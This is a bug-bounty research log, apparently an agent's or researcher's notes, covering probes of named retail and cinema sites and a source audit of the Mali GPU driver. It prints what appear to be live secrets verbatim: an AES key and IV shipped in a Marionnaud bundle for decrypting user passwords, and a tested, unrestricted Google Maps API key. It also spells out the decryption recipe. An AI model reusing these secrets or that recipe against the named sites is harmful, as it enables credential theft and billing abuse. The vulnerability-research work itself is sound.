`bdese.marionnaud.fr` serves `main.ff712824.chunk.js` (50,129 bytes). The CRA build
inlines `REACT_APP_*` values at compile time, and this is what landed in the bundle:

```js
{secretKey:"vBwLT7hUiWVXDsUw8y3U", secretIv:"u6og3KkUkMXMKnpVVucr",
 encryptionMethod:"aes-256-cbc"}
```

The map's `utils/encryption.ts` says what that key is for:

```ts
decryptUser(user: User | undefined): User | undefined {
    const oldPasswords = !ObjectUtils.isNullOrUndefined(user!.oldPasswords)
      ? user!.oldPasswords!.map((oldPassword) => this.decryptData(oldPassword))
      : ArrayUtils.empty();
    return {
      createdAt: user!.createdAt,
      email: this.decryptData(user!.email),
      firstName: this.decryptData(user!.firstName),
      id: user!.id,
      lastName: this.decryptData(user!.lastName),
      password: this.decryptData(user!.password),
      phone: this.decryptData(user!.phone),
      position: this.decryptData(user!.position),
      role: this.decryptData(user!.role) as Roles,
      oldPasswords,
    };
}
```

and `apiTypes.ts` confirms what the API returns:

```ts
interface User {
    id: string;
    firstName: string;
    lastName: string;
    role: Roles;
    position: string;
    email: string;
    password: string;
    oldPasswords?: string[];
    phone?: string;
    createdAt: Date;
}
```

### The chain, stated plainly

1. The API returns user records with `password` and `oldPasswords[]` encrypted.
2. The front end decrypts them in the browser to render them.
3. The key and IV that do the decrypting are in a file any visitor can fetch.
4. Key derivation is `sha512(secretKey).substring(0,32)` for the key and
   `sha512(secretIv).substring(0,16)` for the IV -- both fully specified in the
   public source, so the derivation adds nothing an attacker does not already have.

Anyone who can read one encrypted record can read it in clear. That is reversible
encryption of credentials, keyed by a public value.

### What I did not do

**I did not decrypt anything.** Decrypting a record means reading a real person's
password, and that is not a step a probe takes to prove a point -- the proof is the
key sitting in a public file next to the code that uses it.

No user record was fetched: `/users` and `/me` both return 401, and obtaining one
would require an authenticated session, which is on hold.

### Severity, honestly

This is the strongest thing found in this project. The exposure is not the stack
trace and not the `env: development` string; it is that the API treats passwords as
recoverable data and ships the means to recover them.

What is **established**: the key, the IV, the method and the derivation are public;
the API's own type declares `password` and `oldPasswords`; the client decrypts them.

What is **not established**: that a record can be obtained without authentication.
The gated routes refuse. So this is a critical design defect whose exploitability
depends on one missing piece I have not taken.

## The reset and login routes validate, and still leak the stack

Two POST routes probed once each, with an address that cannot exist
(`kataha-probe@kataha-probe.invalid`, reserved by RFC 2606 so nothing is mailed) and a
password that cannot be anyone's:

| route | status | outcome |
|---|---|---|
| `/resetToken` | 400 | `{"validation":{"email":{"message":"Adresse email incorrecte"}}}` |
| `/login` | 400 | `child "email" fails because ["email" must be a valid email]` |

Both refuse on syntax before touching an account, which is correct and means neither
request reached any record. **Account enumeration was therefore not testable**: a
syntactically invalid address never gets far enough for the answer to differ by
account.

### What they do leak

Both 400s carry a stack:

```
at exports.resetPasswordToken (/app/controllers/user.js:147:15)
at errorHandler (/app/helpers/errors.js:62:15)
at async wrapper (/app/helpers/asyncExpress.js:38:28)
```

That is a sixth and seventh route disclosing internal layout -- controller file,
function name, line number, helper module -- on top of the five gated routes already
recorded. The error handler is the common origin: `errors.js:62` formats every error
into a response that includes the stack.

### Why this matters more than the count

A single error formatter is the reason. Fixing it is one change, and the same change
closes `/me`, `/users`, `/documents`, `/sections`, `/structure`, `/resetToken` and
`/login` at once. That is a better report than seven separate notes.

## Two veriff API hosts, and the answer is the ingress until it is not

`alchemy.veriff.com` and `api.us.veriff.me` return an ingress HTML page for most
paths:

```
<head><title>An error occurred on the server (default backend)</title>
```

Two paths answer differently, and the difference is the whole observation:

| host | path | body |
|---|---|---|
| `alchemy.veriff.com` | `/api` | `{"message":"Route not found","code":"E00002"}` |
| `api.us.veriff.me` | `/v1/sessions` | `{"status":"fail","code":null,"message":"Cannot GET /v1/sessions"}` |

An ingress does not say "Route not found" with an error code, and it does not say
`Cannot GET` in Express's phrasing. Both are an application answering, so both
prefixes are routed past the ingress and into a service.

### What is under them

`/api`, `/api/`, `/api/v1`, `/api/health`, `/api/status`, `/api/config`, `/api/version`
all return the same `Route not found` on alchemy -- the prefix is routed, and none of
those names is a resource. `/api-docs` falls back to the ingress, so that name is not
routed at all.

On `api.us.veriff.me`, `/v1/sessions`, `/v1/session`, `/v1/status` and `/v1/health` all
return `Cannot GET <path>`. The Express router is mounted and none of these is a GET
route.

### The route that would answer

`Cannot GET /v1/sessions` is Express saying the path is known to the router but not
for this verb. `POST /v1/sessions` is very likely the session-creation route of a
verification product.

**I did not send it.** Creating a session is a state change, and the finding would be
"a POST route exists" -- which is the documented purpose of the API, not a defect.
Nothing in the unauthorised GET surface justifies the write.

### What this round is worth

Two API hosts on a verification programme, both fronted by an ingress, both with a
routed JSON service behind it, and no unauthenticated GET route found under either
prefix. That is a closed surface. The 77 earlier probes on this programme were all
`absent`; these are the first two that answered with a server rather than a proxy.

## Three programmes became fifteen, and the hit rate did not move

The probe store held three programmes and 25 hosts. A sweep of the next thirty
Intigriti programmes, at a 120-host ceiling, changed that:

| | before | after |
|---|---|---|
| programmes with provenance | 3 | **15** |
| hosts probed | 441 | **560** |
| paths on record | 3,107 | **3,951** |
| probes with provenance | 176 | **1,020** |
| interesting | 15 | **20** |

1,055 checks across 119 hosts produced **five hits, all source maps** -- and all five
are the same 276-byte file on five kruidvat hosts:

```
speelgoedfolder.kruidvat.nl   /assets/sentry.a548f24e49bd11c8d62b.js.map  276B
depliantdejouets.kruidvat.be  /assets/sentry.a548f24e49bd11c8d62b.js.map  276B
folder.kruidvat.be            /assets/sentry.a548f24e49bd11c8d62b.js.map  276B
speelgoedfolder.kruidvat.be   /assets/sentry.a548f24e49bd11c8d62b.js.map  276B
magazine.kruidvat.be          /assets/sentry.a548f24e49bd11c8d62b.js.map  276B
```

A 276-byte map is not a map. It is almost certainly a truncated or placeholder
response, and five hosts returning the same file at the same size is one artefact
served five times rather than five findings.

### The number that matters

**20 interesting of 3,951 paths is 0.51%.** Before this sweep it was 0.48%. The
hit rate moved by three hundredths of a percent across a 27% increase in coverage.

That is the useful measurement of the round: widening the corpus did not improve the
rate, it only added volume. If the rate is the thing to improve, more hosts is not
the lever.

### Provenance is now the majority of new work

1,020 of 3,951 probes carry a programme. The 2,931 without it are the rows written
before the column existed, and they are now outnumbered by rows that can be traced.

## The equation had a population of one, and its one case was normal

`case_equivalent` was run against the hosts that carry both provenance and a recorded
live path. That set is **six hosts**, and after requiring a canary that also answers
200 -- needed to tell a resource from a fallback -- it is **one**.

On that one host:

```
/static/js/2.320443c9.chunk.js.map   200  application/octet-stream  the map
/static/js/2.320443c9.Chunk.js.map   200  text/html   2051B          the SPA shell
/kataha-canary-case-9f21             200  text/html   2051B          the SPA shell
```

The flipped spelling is not a resource; it falls through to the shell, exactly like
the canary. **A static file server being case-sensitive is correct behaviour**, and
`case_equivalent` is the wrong equation for a file path -- it is only meaningful where
two spellings are supposed to reach one handler, such as an API route.

### Two things this round measured

**The equation's population.** Before running a check, the number of hosts that
satisfy its preconditions has to be counted. Here it was one. A result drawn from one
host is an anecdote with a percentage sign on it.

**The store's shape.** Of 560 hosts and 3,951 paths, only six carry both provenance
and a live non-meta path. The reason is that `exists_flag` is almost always false --
a sweep asks thirty conventional names and most answer nothing. So the population for
any equation about *live resources* is a thin slice of the population for *hosts*, and
the two were being confused.

### What would make this equation useful

Not more hosts. A larger set of live paths on hosts whose responses can be told apart
from their fallback -- which means the equation needs to run where resources are
plentiful, and that is inside an API, not at its edge.

## The severity I wrote by hand was wrong twice

The marionnaud report carried `7.7 High` and a note that `PR:N` would make it `9.1
Critical`. Both were arithmetic I did in my head. A CVSS calculator
(`kataha/core/cvss.py`, checked against eight published vectors) says:

```text
CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N   ->  6.5 Medium
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N   ->  7.5 High
```

So the finding was overstated by one band, and the escalation I warned about was not an
escalation to Critical but to High. Both documents are corrected.

That is the second and third severity claim in this project to be wrong on first writing
(the XStream report went from Critical to 8.1 High for the same reason). A severity written
by hand is a guess with a decimal point on it.

## The pipeline, as gates

`kataha/services/pipeline.py` encodes the eight stages and refuses each transition whose
gate fails. The gate that matters most:

> a claim whose `held` is `None` — not measured — must appear in `not_established` before
> the finding may be called measured.

So a report cannot assert more than it measured without the author naming what they did
not check. Both real findings advance to `rendered` and stop at `submitted`, because
neither has been filed.

```text
$ python -m kataha.cli.main pipeline check kataha/knowledge/findings/marionnaud-bundle-key.json
discovered     ok
hypothesised   ok
measured       ok
remediated     ok
scored         ok
rendered       ok
submitted      BLOCKED  no submission reference
```

## A .env file is served, and it is a localhost one

The probe store held 20 paths recorded as existing. Nineteen are source maps. The
twentieth is the only `env_file`:

```text
www.superdrugmobile.com   /.env   200   557B
```

Scope was checked before it was fetched: `www.superdrugmobile.com` is an explicit asset of
the superdrug programme, not covered by the `*.superdrug.com` wildcard but listed on its
own.

It is real. 200, `application/octet-stream`, 557 bytes, 13 of 13 non-empty lines shaped
`KEY=VALUE`, body beginning `REACT_APP_CONTEXT=/register`, no doctype.

### And it is not what I expected

The hypothesis was a leaked env file carrying credentials. Measured, every value is a
localhost default:

```text
REACT_APP_SALES_PORTAL_API_DOMAIN     http://localhost:8080/sales-portal-api/
REACT_APP_CMS_API_DOMAIN              http://localhost:4444/sales-portal-cms/
REACT_APP_SALES_PORTAL_PUBLIC_URL     http://localhost:3000/sales-portal-ui/
REACT_APP_SELFCARE_PUBLIC_URL         http://localhost:4200/dashboard/
REACT_APP_SELFCARE_API_ENDPOINT       http://localhost:8091/dx
REACT_APP_RESELLER_NAME               superdrug
REACT_APP_CMS_PROJECT_NAME            sales-portal
REACT_APP_GTM_ID                      (empty)
REACT_APP_GTM_EVENTS                  (empty)
REACT_APP_GTM_AUTH                    (empty)
REACT_APP_GTM_PREVIEW                 (empty)
```

So the claim "credentials are exposed" is **refuted**. The claim that survives is smaller:
a development env file reached the production web root, and it names the project layout.

That is worth reporting and it is worth reporting as what it is. 5.3 Medium by the
calculator, but the interesting part is not the file — it is that a build artefact nobody
meant to publish was published. The next artefact from the same pipeline may not be
harmless.

Every name is `REACT_APP_*`, which Create React App inlines into the bundle at build time,
so the values are already public. The defect is the file, not the values.

### What this round is worth

One finding, low. But it is the first one in five rounds, and it came from reading the
store's own `exists_flag` column rather than from touching a new host.

## The size I recorded was my own read limit

The probe store held 19 source maps. Thirteen were recorded at 20,000 or 19,999 bytes --
because 20,000 is the cap this project reads with. I had been treating that number as the
file's size.

Measured with HEAD, one of them is 6,904,600 bytes:

```text
bdese.marionnaud.fr   HEAD Content-Length 6,904,600   recorded 20,000
```

So "20,000B" in the store means "at least 20,000B, and I stopped looking". It is a lower
bound wearing the clothes of a measurement. That is the same mistake this project keeps
making, in a new place: an absence of distinction read as a positive fact.

### And my map validator did not know indexed maps

Five kruidvat files were recorded as 276 bytes and dismissed earlier as "not a map". They
parse as `{version, file, sections}`, which is the indexed form of the source map format:

```json
{"version":3,"file":"sentry.a548f24e49bd11c8d62b.js","sections":[{"offset":{"line":0,"column":0},
 "map":{"version":3,"file":"sentry.a548f24e49bd11c8d62b.js","mappings":"AAAA;AACA;AACA",
 "sources":["sentry.a548f24e49bd11c8d62b.source.js"],"names":[]}}]}
```

Three lines of mapping and no content. The substance of the earlier conclusion holds -- it
is a stub -- but the reason I gave was wrong. It is a valid map that carries nothing, not
an invalid map.

## A full source map on the superdrug registration portal

`www.superdrugmobile.com/register/static/js/main.9e8a61d7.js.map` is 3,738,411 bytes:

```text
version 3 | 322 sources | 322 of 322 with non-empty sourcesContent
121 of those sources are first-party, not node_modules
```

The first-party set includes:

```text
Api/Hybris/HybrisAuthenticationApi.ts
Api/Sales/BraintreeApi.ts
Utilities/SessionUtilities.ts
ApplicationContext.tsx
Types/Reseller.ts
Model/Sales/SimOnlyPlan.ts
Components/Navigation/SuperdrugNavigationBar.tsx
```

### What is in it

The original TypeScript of a payment-adjacent registration portal: Braintree client-token
generation, Hybris OAuth code exchange, session storage, and the reseller configuration
model.

Concrete endpoints disclosed:

```text
POST /hybris/exchange-token
POST /payments/braintree/generate-client-token
```

### What is not in it

**No credential.** A scan of all 121 first-party files for a secret-shaped name next to a
high-entropy literal returned 13 candidates, and all 13 were API paths that happened to sit
near the word "token". `SessionUtilities.ts` stores whatever it is handed in
`sessionStorage` and holds no key material.

So the claim "secrets are exposed" is refuted. The claim that survives is source-code
disclosure with reconnaissance value.

### The pattern across both findings

`.env` and `main.js.map` are on the same host, from the same build. Neither belongs in a
production artefact. The env file happened to carry localhost values and the map happened
to carry no secrets -- that is luck about the contents, not about the exposure.

## Six hosts had no provenance, and five of them had one all along

54 paths across six hosts were recorded without a programme, and this project treats a
row without provenance as unprobeable -- a host whose programme is unknown cannot be shown
to be in scope, so it is not touched. That rule is right. What was wrong was the inference
I drew from it: I had been reading "no provenance" as "no authorisation" rather than as
"nobody looked".

The response cache is URL-keyed and holds a thousand entries, including programme detail
payloads fetched earlier. Searching it for the six hostnames cost no request at all, and
every one of them was in an asset list already on disk:

| host | platform / programme | tier | paths |
|---|---|---|---|
| `booking.mjrtheatres.com` | intigriti / website | **Tier 1** | 8 |
| `my.account.posti.fi` | intigriti / postibugbounty | Tier 2 | 8 |
| `tuleasiakkaaksi.posti.fi` | intigriti / postibugbounty | Tier 2 | 8 |
| `knowledge.cloud.coveo.com` | intigriti / coveopublicbugbounty | Tier 2 | 12 |
| `hyves.nl` | intigriti / hyves | Tier 2 | 8 |
| `app.fizzy.do` | hackerone / id 67 | — | 10 |

46 of the 54 paths now carry a programme. They had been sitting unusable for rounds.

### The one that stays excluded

`app.fizzy.do` is in scope for reports and explicitly not eligible for a bounty:

> **Note**: Fizzy is not eligible for bounties as it's a free app.

YG's rule is that unpaid findings are not wanted, so the host is not attributed and its
ten paths stay unused. Recording the reason matters as much as recording the others: a row
left blank without a note looks like an oversight next round.

### How the attribution is written

`SqliteProbeStore.attribute(host, platform, programme, evidence)` refuses to run without an
evidence string. A guessed provenance would authorise a probe that was never authorised,
which is worse than leaving the row blank, so the function cannot be called casually.

## A 13.4 MB source map on a Tier 1 cinema booking host

`booking.mjrtheatres.com` is a **Tier 1** asset of the Kinepolis Group programme, and it
only became usable last round when the response cache gave it a provenance. Its eight
recorded paths were seven misses and one map.

```text
HEAD  200  Content-Length 13,446,870  Content-Type text/plain
GET   13,446,870 bytes
version 3 | 2,663 sources | 2,663 of 2,663 with sourcesContent
708 of those sources are first-party
```

The first-party set is the application: `src/services/RestUtilities.ts`,
`src/services/JourneyService.ts`, `src/services/PeachErrorResolver.ts`,
`src/constants/peachCodes.ts`, `src/store/ActionCreators.ts`, and 703 more.

### No credential in it

The scan from the previous round was corrected before it was run again: a candidate must
be a non-path, non-URL literal next to a secret-shaped name. Twelve survived that filter and
all twelve were noise:

- eleven were the string `'password'` in `PasswordInput.tsx` and its siblings, used as a
  form field id;
- one was `'spreedly-cybersource-device-fingerprint'`, a `<script>` element id.

So the claim "secrets are exposed" is refuted here too.

### What the source does disclose

Two mechanisms, both worth naming in a report even though neither is itself a defect:

`RestUtilities.ts` sets no `Authorization` header at all. Requests carry a per-call
`Turnstile-Token` and replay a server-issued `X-Turnstile-PreClearance` token, which the
client stores in redux and resends:

```ts
turnstileToken && headers.set('Turnstile-Token', turnstileToken);
preClearanceToken && headers.set('X-Turnstile-PreClearance', preClearanceToken);
...
responsePreClearanceToken = response.headers.get('X-Turnstile-PreClearance');
```

And `useMockedCypher.ts` takes two parameters straight from the URL:

```ts
const testId = searchParams.get('testId') ?? '';
const testCaptureId = searchParams.get('testCaptureId') ?? '';
window.sessionStorage.setItem(testIdKey, testId);
```

which `RestUtilities` then sends to the server as headers, and which `isAutomatedTest()`
uses to suppress the Didomi consent script.

### What that does and does not mean

**Established:** any visitor can append `?testId=x` and put their own browser into the
application's automated-test mode, and the client will advertise that to the server on
every subsequent request.

**Not established:** whether the server acts on it. Suppressing the consent script is a
client-side effect on the visitor's own session and is not a defect. Whether a
client-supplied `testId` changes server-side authorisation is a different question, and
answering it means sending requests into a payment flow — which the programme asks be kept
to "an absolute required minimum" and which I did not do.

That question is recorded as an unmeasured claim, and the pipeline refused to let this
finding advance until it was declared:

```text
measured  BLOCKED  unmeasured claim is not declared in not_established:
                   'that test mode weakens server-side authorisation'
```

The first attempt at declaring it used my own paraphrase of the claim rather than the
claim itself, and the gate refused that too. The declaration has to name the claim exactly.

## A public config endpoint, eight keys, and one that matters

The booking application fetches its configuration from an unauthenticated endpoint.
Found by reading the source map rather than by probing: `SignupLanding.tsx` calls it on
mount.

```ts
response = await backend.post('/api/Config', {
  selectedLanguageCulture: cookies.preferredLanguageCulture ?? searchParams.get('culture'),
  circuitId: circuitId ? parseInt(circuitId) : 0,
});
```

One request, 200, 93,076 bytes, and `config` holds 56 fields. The ones that look like
credentials:

| field | value | verdict |
|---|---|---|
| `gmapsApikey` | `AIzaSyDMnOJKJFJr0D8QgU9XJfMxOPtZPNKW_is` | **tested** |
| `sentryDsnKey` | `https://3cbf...@o4505959044874240.ingest.sent...` | public by design |
| `turnstileSiteKey` | `0x4AAAAAAAZw2og3tXE2Nww8` | public by design |
| `didomiApiKey` | `d7747b32-58b9-4d2d-b071-5f2922b7555c` | public by design |
| `gTagId` / `gTagIdInternal` | `G-KB41W23PEL` / `G-DXQ9G6D1M4` | public by design |

Only the Maps key is worth a question, because only a Maps key can be left unrestricted.

### Two requests to Google, and what they said

**First**, against the Static Maps API:

```text
403  This API is not activated on your API project.
```

That is not a referrer refusal, so it proves nothing either way. Measuring the wrong
endpoint and reading the error as an answer would have been the same mistake as the last
three rounds.

**Second**, against the Embed API the site's own source names
(`https://www.google.com/maps/embed/v1/place`), with no `Referer` header:

```text
200  text/html  2,403 bytes
```

A browser key that is referrer-restricted rejects exactly that request. This one did not.
**The key is usable by anyone who reads the public config.**

Two requests in total. The programme asks for "an absolute required minimum" and this is
the minimum that answers the question; a third would not have told me anything new.

### And it scores zero

```text
CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:N   ->  0.0  none
```

There is no confidentiality, integrity or availability loss. The impact is quota
consumption and billing, and **CVSS has no metric for money**. The score is not wrong; the
instrument does not measure this.

### What that means for the decision

The finding is real and verified. It is also, by YG's rule — no bounty, no submission —
not worth filing: an unrestricted Maps key is routinely triaged as informational.

So it stays in `kataha/knowledge/findings/` at `severity none` and is **not** proposed for
submission. Recording it costs nothing; filing it spends the programme's attention on a
report that cannot pay.

That is the distinction this round is actually about: **severity and value are different
questions.** A finding can be true, verified, and still not worth a submission.

## 128 programmes untouched, and the top of the list is not reachable

Twenty of 148 Intigriti programmes had ever been probed. All 128 remaining offer a bounty.
Ranked by reward ceiling:

| handle | ceiling | state |
|---|---|---|
| `captureourflag` | 51,337 | Open — CTF format, not a vulnerability hunt |
| `altera` / `amd` | 30,000 | **Suspended** |
| `arm` | 20,000 | Open |
| `trustedfirmware` | 20,000 | **Suspended** |
| `nvidiapublicbugbounty`, `capitalcom`, `grafanaossbbp`, `bmwgroup-automotive`, `privatebankdelen`, `yahoo`, `dropbox` | 15,000 | mixed |

Three of the top six are suspended, and `captureourflag` is a capture-the-flag event rather
than a target. That leaves `arm` at 20,000 as the first real candidate.

### Arm is a source and firmware audit, not a web target

Its whole scope is two assets:

```text
Firmware: Mali Command Stream Frontend (CSF) Firmware   mali_csffw.bin
Software: Mali GPU Kernel Driver                        mali_kbase.ko
```

> Only vulnerabilities that are exploitable through userspace mapped Command Buffers,
> and/or Kbase syscalls available to unprivileged userspace attackers (in EL0) are in scope.

That is precisely the work this project's CVE corpus and source-audit tooling were built
for -- 3,418 advisories, 19 patterns, `sourceaudit`, `taintscan`, `callgraph`, `siblings`.
It is also the work that produced the XStream finding.

### And the artefacts are not reachable

```text
GET https://developer.arm.com/downloads/-/mali-drivers/                -> 403
GET https://developer.arm.com/downloads/-/mali-drivers/kernel-drivers  -> 403
```

Two requests, both refused before any content. Whether that is a bot rule or an
account gate is not something a third request would settle.

So the round ends here, and the reason is recorded rather than the finding. Arm is a
legitimate next direction and it needs an account or a browser session to obtain
`mali_kbase` — the same dependency as the BDES account: **an artefact only YG can supply.**

### What this round is worth

Not a finding. A ranked map of what is left, and one candidate moved from "promising" to
"blocked on an artefact I cannot fetch". That is the difference between a round that
looked busy and a round that narrowed the search.

## Preparing for Arm, and the keyword search was lying

YG is obtaining the Mali artefacts, so this round was spent getting the ground ready.
The corpus is the first thing that has to be right: source-audit findings are hypotheses
about *patterns*, and a pattern census built on the wrong rows is worse than none.

### The corpus had no Mali at all, and a search that said it did

```sql
SELECT ... WHERE lower(summary) LIKE '%mali%'
```

returned **95 advisories**. Every one of them was about something *malicious*.
`mali` is a substring of `malicious`, so the query was matching the wrong word entirely.

With word boundaries instead:

```sql
WHERE summary GLOB '*[^a-zA-Z]Mali[^a-zA-Z]*' OR summary GLOB '*Kbase*' ...
```

the answer was **0**.

Then `cve ingest --keyword mali --limit 400` ran and reported `stored=400`. The count grew
from 3,418 to 3,818 and the real answer was still **0** — of the new rows, 493 contain
`malicious`.

**The ingest command reports what it stored, not what it found.** `stored=400` reads like
success and means "400 rows were written", which is true and useless.

### What actually worked

`--keyword mali_kbase`, an identifier rather than a word:

```text
nvd: seen=2 stored=2 classified=2
```

Two advisories, and both are real:

| ident | severity | location | impact |
|---|---|---|---|
| CVE-2021-39793 | high | `kbase_jd_user_buf_pin_pages` in `mali_kbase_mem.c` | out-of-bounds write from a logic error, local privilege escalation |
| CVE-2022-20186 | high | `kbase_mem_alias` in `mali_kbase_mem_linux.c` | arbitrary code execution from improper input validation, local privilege escalation |

Both are in the memory-management ioctl surface, which is exactly what the Arm scope
describes: *"Kbase syscalls available to unprivileged userspace attackers (in EL0)"*.

Classified patterns: `boundary_missing` for the first; `object_substitution`,
`send_recv_asymmetry` and `sibling_omission` for the second.

### What two advisories are worth

Not much, and that is the honest number. Two rows cannot support a pattern census, and
they are Android-coordinated disclosures that name the function but publish no diff.

What they do provide is **where to look first**: `mali_kbase_mem.c` and
`mali_kbase_mem_linux.c`, around the user-buffer and alias paths. When the artefact
arrives, the first question is whether those functions have sibling paths that repeat the
same shape — which is what `siblings` and `analog` exist for.

### The pattern that keeps recurring

This is the fifth time in six rounds that a search returned a confident wrong answer:
`'programme' in s` matched a docstring, a size matched my read cap, "no provenance" read
as "no permission", a Static Maps error read as a referrer verdict, and now `mali` matching
`malicious`.

**A substring match is not a match.** Every one of these was a query whose result set was
plausible in shape and wrong in content.

## Reverse engineering becomes a standing capability

YG's direction: source and binary reverse engineering joins the field. That needs a tool,
not a round of enthusiasm, so this round built one and measured it.

### What the machine can actually do

```text
objdump / readelf / nm / strings / gdb / r2 / rizin / ghidra / binwalk   absent
gcc / clang / ld / as / arm-none-eabi-gcc                               absent
java, python                                                            present
capstone, pyelftools, pefile, unicorn, keystone                         present
```

No external RE toolchain, but a complete Python one: disassembly, ELF parsing, PE parsing,
emulation and assembly. That is enough to build on, and building on it is cheaper than
installing a toolchain that this machine has no compiler for anyway.

### The technique the tool exists for

A vendor ships v1, then v2. The advisory names a function, or names nothing. **Diff the two
builds and the code that moved is where the fix is — and where the unfixed sibling usually
still is.** That is how a two-row corpus becomes a hypothesis about a specific function.

`kataha/services/firmdiff.py` compares two ELF builds section by section in fixed windows
and reports offsets, not verdicts. Two design choices keep the output useful:

- **Similarity is computed on mnemonics only.** An operand that shifts by four bytes is not
  a change of behaviour. Comparing operands makes every build look entirely different, and
  a diff that reports everything locates nothing.
- **A change carries evidence on both sides** — size, digest, and the disassembled
  mnemonics. `by_similarity(0.6)` separates "this was patched" from "this was rewritten".

### Verified end to end

No compiler exists here, so the tests build ELF files byte by byte and assemble the code
with keystone. Six tests, all passing, and the CLI was run for real:

```text
$ python -m kataha.cli.main firmdiff compare old.elf new.elf
before ...\old.elf
after  ...\new.elf
  sections compared: 1

changes: 1

    offset    before     after   similar
         0         8         8      1.00
```

One instruction differs in its operand; similarity 1.00 says "patched", not "rewritten".
That is the output the Mali work will need.

### Two defects the round caught in its own code

`arrgs.arch` — a typo that `--help` does not reach. Caught by running the command on real
fixtures rather than trusting that it parsed.

`compare(a, b, args.arch)` — `arch` is keyword-only in the service, so passing it
positionally raised `TypeError` at runtime. Caught the same way.

Both are the same lesson: **a command that parses is not a command that runs.**

### Field scope, counted twice

The first count of programmes in the firmware/embedded/kernel field returned **2**, because
the keyword list held artefacts (`firmware`, `kernel`, `gpu`) and not vendors — so Arm was
not in its own field.

The second returned **9**, and included `newpharma` and `shopapothekesites` because `arm`
matches `pharma`. That was one step after writing lesson 24 about exactly this.

The third used `Term(..., identifier=True)` and returned **4**:

```text
altera              30,000  Suspended
amd                 30,000  Suspended
arm                 20,000  Open
bmwgroup-automotive 15,000  Open
```

Four is the honest number, and two of them are suspended. The field is narrower than it
looks, which matters for planning: Arm is not one of several options, it is half of what is
reachable.

## mali_kbase is public, and I had been asking the wrong party for it

The 403 from `developer.arm.com` was read as "an artefact only YG can supply". That was
wrong, and it was wrong in the same shape as the last five rounds: **a refusal from one
source read as a fact about the artefact.**

Mali Kbase is GPL-licensed code that ships inside OEM kernel trees. Arm's download page is
the official channel, not the only one.

### The search, in order, with what each attempt returned

| source | result |
|---|---|
| `developer.arm.com/downloads/-/mali-drivers/kernel-drivers` (bare client) | 403 |
| the same URL with a browser User-Agent and Accept headers | **403** — so the block is not about the client |
| ChromiumOS `third_party/kernel` `drivers/gpu/arm` (two branches) | 404 — not carried there |
| `android.googlesource.com` common kernel `drivers/gpu` | 200, but the mainline tree has no Mali |
| **`rockchip-linux/kernel` @ `develop-5.10`** | **200 — `drivers/gpu/arm/` holds `bifrost`, `midgard`, `mali400`** |

The Rockchip tree carries it because Rockchip SoCs ship Mali GPUs. The same tree is
mirrored as `armbian/linux-rockchip @ rk-5.10-rkr6`.

### What is actually there

```text
drivers/gpu/arm/bifrost/Kbuild     MALI_RELEASE_NAME ?= '"g25p0-00eac0"'
drivers/gpu/arm/bifrost/           16 directories, 0 loose .c files
```

The layout is the real Kbase shape, not a stub:

```text
arbiter/   backend/  context/  csf/   debug/  device/  gpu/  hw_access/
hwcnt/     ipa/      jm/       mmu/   platform/  tests/  thirdparty/  tl/
```

C sources counted in the first twelve directories alone: **117**, of which `csf/` holds 62.
`csf` is the Command Stream Frontend — the same firmware boundary Arm's scope names.

**Bifrost g25p0** satisfies the scope's "r49p1 and above" for the Bifrost line.

### What this changes

The dependency I reported as blocking was not blocking. Arm needs no account, no browser,
and no favour: it needs the vendor tree that already mirrors it.

That is worth stating plainly because I spent a round deferring on it: **"I cannot obtain
this" was a conclusion drawn from one 403.**

### And what it does not change

Two files named by the two CVEs — `mali_kbase_mem.c` and `mali_kbase_mem_linux.c` — are
not at the top level of `bifrost/`. They are somewhere in the 16 subdirectories, and the
next round's job is to locate them and read the alias and user-buffer pin paths.

The driver version is g25p0; the CVEs are from 2021 and 2022. **The fixes may already be
present**, which would make this a study of a patched function rather than a live defect.
That is the first thing to establish, and it is measurable by reading the code.

## The Mali source is on disk, and the first CVE is already fixed in it

```text
runs/repos/mali2/drivers/gpu/arm/bifrost   C 179, H 204
MALI_RELEASE_NAME = "g25p0-00eac0"          Bifrost
```

### Getting it took three attempts, and the first two were my fault

| attempt | result | cause |
|---|---|---|
| `--depth 1 --filter=blob:none --sparse` | checkout failed, then a re-checkout ran **970 seconds** before I killed it | the blob filter makes the checkout fetch every file individually |
| `--depth 1 --sparse` without the filter | clone **24.9 s**, but 0 files checked out | `git sparse-checkout set` did not materialise the tree |
| plus `git checkout HEAD -- drivers/gpu/arm/bifrost` | **C 179, H 204** | the explicit path checkout is what actually writes files |

The 970-second job is the one that made the missing time budget obvious. Of 51 jobs this
project has run, nine exceeded ten minutes and the longest ran 1,572 seconds; waiting on
those is not work.

`kataha/core/budget.py` now states the policy: **600 s default, no single wait over 240 s**,
and `verdict()` returns `kill` rather than `wait` once the budget is spent. A job that has
already finished is always collected, whatever the clock says, because the work is done.

### CVE-2022-20186: fixed

The advisory names `kbase_mem_alias` in `mali_kbase_mem_linux.c`. It is there, at line
1745, and the overflow it describes is guarded:

```c
max_stride = div64_u64(U64_MAX, nents);

if (stride > max_stride)
        goto bad_size;

if ((nents * stride) > (U64_MAX / PAGE_SIZE))
        /* 64-bit address range is the max */
        goto bad_size;

*num_pages = nents * stride;

if (!kbase_alias_size_is_valid(kctx->kbdev, *num_pages))
        goto bad_size;
```

Two independent checks before the multiplication is trusted, plus a validity call on the
result. **The multiplication is bounded, so the "improper input validation" the advisory
describes is no longer present in g25p0.**

That is the expected outcome, and it is the reason this was measured first: the driver is
g25p0, the CVE is from 2022, and a fix was likely. **Finding that a two-year-old CVE is
patched is a result, not a failure** — it means the code that was fixed is the code worth
reading for the sibling that was not.

### CVE-2021-39793: the function is gone

`kbase_jd_user_buf_pin_pages` returns **0 matches** across 383 files. The function the
advisory names does not exist under that name in g25p0.

That is three-state territory: the function is **absent**, which is not the same as
"the bug is absent". It was renamed, split, or absorbed into another path. Locating where
its logic went is the next step, and it is not something to claim without looking.

## sourceaudit on 383 Mali files: one candidate, and it is wrong

```text
files scanned: 383
candidates:    1
  boundary_missing  csf/mali_kbase_csf_firmware_core_dump.c:372
```

One hit in 383 files is not a good sign. Either the code is clean, or the check is looking
for the wrong shape.

### The candidate

```c
note_name_sz = strlen(name) + 1;
note_sz = sizeof(struct elf32_note) + roundup(note_name_sz, 4) +
          sizeof(struct elf_prstatus32);
note = kmalloc(note_sz, GFP_KERNEL);
if (!note)
        return 0;
...
memcpy(note + 1, name, note_name_sz);
memcpy((char *)(note + 1) + roundup(note_name_sz, 4), prs, sizeof(*prs));
```

